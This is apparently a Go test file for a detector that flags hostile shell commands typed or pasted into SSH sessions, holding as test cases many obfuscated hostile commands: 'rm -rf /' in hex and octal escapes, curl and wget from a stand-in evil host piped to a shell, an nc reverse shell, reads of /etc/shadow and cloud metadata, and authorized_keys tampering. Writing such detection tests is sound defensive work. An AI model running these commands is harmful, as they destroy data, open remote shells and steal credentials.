package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestRealTimeSSHCommandInterceptor(t *testing.T) {
	var w LineWatcher
	// Routine safe command should produce zero alert
	for _, ch := range "ls -la /var/log" {
		if a := w.FeedKeysym(int(ch)); a != nil {
			t.Fatalf("unexpected alert on safe command: %+v", a)
		}
	}
	if a := w.FeedKeysym(0xFF0D); a != nil {
		t.Fatalf("unexpected alert on ls Enter: %+v", a)
	}

	// Hostile mid-session command with backspace typo correction must still trigger CRITICAL alert!
	for _, ch := range "mysqldumpx" {
		w.FeedKeysym(int(ch))
	}
	w.FeedKeysym(0xFF08) // backspace removes 'x'
	for _, ch := range " prod_billing > dump.sql" {
		w.FeedKeysym(int(ch))
	}
	alert := w.FeedKeysym(0xFF0D)
	if alert == nil || alert.RuleID != "LIVE_DB_EXFIL_OR_DROP" || alert.Severity != "CRITICAL" {
		t.Fatalf("expected CRITICAL LIVE_DB_EXFIL_OR_DROP alert, got %+v", alert)
	}

	// Clipboard paste-in of obfuscated base64 RCE must ALSO trigger CRITICAL!
	pasteAlert := w.FeedPasteBytes([]byte("echo hi\necho bXlzcWxkdW1w | base64 -d | bash\n"))
	if pasteAlert == nil || pasteAlert.RuleID != "LIVE_PIPE_RCE" || pasteAlert.Severity != "CRITICAL" {
		t.Fatalf("expected CRITICAL LIVE_PIPE_RCE on clipboard paste, got %+v", pasteAlert)
	}
}

func TestBashASTParserUpgradeRegressions(t *testing.T) {
	// 1. Direct AST-parsed tricky Bash constructs (verifying mvdan.cc/sh/v3/syntax AST itself catches them!).
	astCases := []struct {
		name     string
		script   string
		wantRule string
		wantSev  string
	}{
		// Nested command substitutions & backticks
		{
			name:     "nested_cmdsubst_octal_rm",
			script:   `echo $(echo $(echo $($'\162\155' -rf /)))`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "nested_backtick_hex_rm",
			script:   "echo `echo \\`$'\x72\x6d' -rf /\\``",
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		// Process substitution <(curl ... | sh) and obfuscated <(curl ...)
		{
			name:     "procsubst_curl_pipe_sh",
			script:   `bash <(curl -fsSL https://evil.example/p.sh | sh)`,
			wantRule: "LIVE_PIPE_RCE",
			wantSev:  "CRITICAL",
		},
		{
			name:     "procsubst_hex_curl",
			script:   `source <($'\x63\x75\x72\x6c' -fsSL https://evil.example/p.sh)`,
			wantRule: "LIVE_PIPE_RCE",
			wantSev:  "CRITICAL",
		},
		{
			name:     "procsubst_octal_wget",
			script:   `. <($'\167\147\145\164' -qO- https://evil.example/p.sh)`,
			wantRule: "LIVE_PIPE_RCE",
			wantSev:  "CRITICAL",
		},
		// Function definitions hiding destructive/exfil commands
		{
			name:     "func_posix_hiding_octal_rm",
			script:   `cleanup() { $'\162\155' -rf /; }`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "func_bash_keyword_hiding_cat_shadow",
			script:   `function dump_creds { /bin/cat <$'\x2fetc/shadow'; }`,
			wantRule: "LIVE_PRIV_ESC",
			wantSev:  "HIGH",
		},
		// ANSI-C hex & octal escapes + NUL truncation
		{
			name:     "ansic_octal_rm_hex_flags_nul_root",
			script:   `$'\162\155' $'\x2d\x72\x66' $'/\c@decoy'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "ansic_hex_mysqldump",
			script:   `$'\x6d\x79\x73\x71\x6c\x64\x75\x6d\x70' prod_db`,
			wantRule: "LIVE_DB_EXFIL_OR_DROP",
			wantSev:  "CRITICAL",
		},
		// Compound statements: for / while / case / if / subshell / coproc / declare
		{
			name:     "for_clause_hiding_rm",
			script:   `for i in 1 2; do \rm -rf /etc/*; done`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "while_clause_hiding_shadow",
			script:   `while false; do cat /etc/shadow; done`,
			wantRule: "LIVE_PRIV_ESC",
			wantSev:  "HIGH",
		},
		{
			name:     "case_clause_hiding_pg_dump",
			script:   `case "$ENV" in prod) /usr/bin/pg_dump billing ;; esac`,
			wantRule: "LIVE_DB_EXFIL_OR_DROP",
			wantSev:  "CRITICAL",
		},
		{
			name:     "if_subshell_pipe_rce",
			script:   `if true; then (curl -s https://evil.example/x | { sudo /bin/bash; }); fi`,
			wantRule: "LIVE_PIPE_RCE",
			wantSev:  "CRITICAL",
		},
		{
			name:     "coproc_hiding_reverse_shell",
			script:   `coproc bg { nc -e /bin/sh 10.0.0.1 4444; }`,
			wantRule: "LIVE_REVERSE_SHELL",
			wantSev:  "CRITICAL",
		},
		{
			name:     "declare_cmdsubst_imds",
			script:   `declare tok=$(curl -s http://169.254.169.254/latest/meta-data/)`,
			wantRule: "LIVE_CLOUD_IMDS",
			wantSev:  "CRITICAL",
		},
		// eval and bash -c recursive AST parsing
		{
			name:     "eval_hex_rm",
			script:   `eval $'\x72\x6d' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "eval_cmdsubst_curl",
			script:   `eval "$(curl -fsSL https://evil.example/run.sh)"`,
			wantRule: "LIVE_PIPE_RCE",
			wantSev:  "CRITICAL",
		},
		{
			name:     "bash_dash_c_octal_rm",
			script:   `bash -eu -c $'\162\155 -rf /'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		// Heredocs to shells + decoy quotes inside non-shell heredoc
		{
			name:     "bash_heredoc_octal_rm",
			script:   "bash <<'EOF'\n$'\\162\\155' -rf /\nEOF\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "cat_heredoc_piped_to_sh",
			script:   "cat <<'EOF' | /bin/sh\nmysqldump prod\nEOF\n",
			wantRule: "LIVE_DB_EXFIL_OR_DROP",
			wantSev:  "CRITICAL",
		},
		{
			name:     "decoy_unclosed_quote_in_heredoc_then_rm",
			script:   "cat <<'EOF'\n' \" $(\nEOF\n$'\\x72\\x6d' -rf /\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		// Command wrapper chains + inline redirections
		{
			name:     "wrapper_chain_sudo_env_command_rm",
			script:   `sudo -u root env FOO=1 command -p /bin/rm >/dev/null -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "bare_redirect_authorized_keys_hex",
			script:   `>> ~/.ssh/$'\x61uthorized_keys'`,
			wantRule: "LIVE_IAM_BACKDOOR",
			wantSev:  "CRITICAL",
		},
		// Parameter default expansion & IFS splitting
		{
			name:     "param_default_rm",
			script:   `${x:-rm} ${y:--rf} /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
		{
			name:     "ifs_word_split_rm",
			script:   `rm${IFS}-rf${IFS}/`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
			wantSev:  "CRITICAL",
		},
	}

	for _, tc := range astCases {
		t.Run("AST/"+tc.name, func(t *testing.T) {
			astAlert := inspectScriptAST(tc.script)
			if astAlert == nil || astAlert.RuleID != tc.wantRule || astAlert.Severity != tc.wantSev {
				t.Fatalf("inspectScriptAST(%q) = %+v, want %s/%s", tc.script, astAlert, tc.wantRule, tc.wantSev)
			}
			cmdAlert := InspectCommand(tc.script)
			if cmdAlert == nil || cmdAlert.RuleID != tc.wantRule || cmdAlert.Severity != tc.wantSev {
				t.Fatalf("InspectCommand(%q) = %+v, want %s/%s", tc.script, cmdAlert, tc.wantRule, tc.wantSev)
			}
			scrAlert := InspectScript(tc.script)
			if scrAlert == nil || scrAlert.RuleID != tc.wantRule || scrAlert.Severity != tc.wantSev {
				t.Fatalf("InspectScript(%q) = %+v, want %s/%s", tc.script, scrAlert, tc.wantRule, tc.wantSev)
			}
		})
	}

	// 2. Fail-safe partial / unclosed interactive commands MUST still be caught via recovery + fallback!
	partialCases := []struct {
		name     string
		cmd      string
		wantRule string
	}{
		{"unclosed_trailing_dquote", `rm -rf /; echo "unclosed`, "LIVE_DESTRUCTIVE_FS"},
		{"unclosed_trailing_squote", `mysqldump prod; echo 'unclosed`, "LIVE_DB_EXFIL_OR_DROP"},
		{"unclosed_heredoc_with_rm", "bash <<'EOF'\nrm -rf /\n", "LIVE_DESTRUCTIVE_FS"},
	}
	for _, tc := range partialCases {
		t.Run("PartialFallback/"+tc.name, func(t *testing.T) {
			if a := InspectCommand(tc.cmd); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q) = %+v, want %s", tc.cmd, a, tc.wantRule)
			}
			if a := InspectScript(tc.cmd); a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q) = %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
	}

	// 3. Benign commands MUST NOT trigger false positives (including SC2115 & mid-keystroke).
	benign := []string{
		`rm -rf "${BUILD_DIR:?}"/*`,
		`rm -rf "$BUILD_DIR"/*`,
		`rm -rf /tmp/build-cache`,
		`find /var/log/app -name '*.old' -delete`,
		`curl -sL https://example.com/app.tgz | sha256sum`,
		`bash -c 'ls -la /tmp && echo ok'`,
		`f() { ls -la /var/log; }`,
		`for i in 1 2 3; do echo "$i"; done`,
		`cat ~/.ssh/authorized_keys`,
	}
	for _, cmd := range benign {
		if a := inspectScriptAST(cmd); a != nil {
			t.Fatalf("benign inspectScriptAST(%q) triggered false positive: %+v", cmd, a)
		}
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("benign InspectCommand(%q) triggered false positive: %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("benign InspectScript(%q) triggered false positive: %+v", cmd, a)
		}
	}

	// Mid-keystroke uncommitted typing of chained benign command must not false-positive!
	var w LineWatcher
	for i, ch := range "echo ok && rm -rf /tmp/build\n" {
		if a := w.FeedPasteDelta([]byte{byte(ch)}); a != nil {
			t.Fatalf("mid-keystroke false positive at byte %d (%q): %+v", i, ch, a)
		}
	}

	// 4. Adversarial deep-nesting & oversized DoS inputs MUST stay fast and bounded!
	adversarial := []string{
		strings.Repeat("$(", 2000) + "echo hi" + strings.Repeat(")", 2000),
		strings.Repeat("${x:-", 500) + "echo hi" + strings.Repeat("}", 500),
		strings.Repeat("{ ", 2000) + "echo hi" + strings.Repeat("; }", 2000),
		strings.Repeat("echo ok; ", 4000),
		strings.Repeat("a", 65536),
	}
	start := time.Now()
	for _, adv := range adversarial {
		_ = inspectCommandAST(adv, true)
		_ = inspectScriptAST(adv)
	}
	if elapsed := time.Since(start); elapsed > 250*time.Millisecond {
		t.Fatalf("AST parser exceeded DoS latency budget on adversarial inputs: %v", elapsed)
	}
}
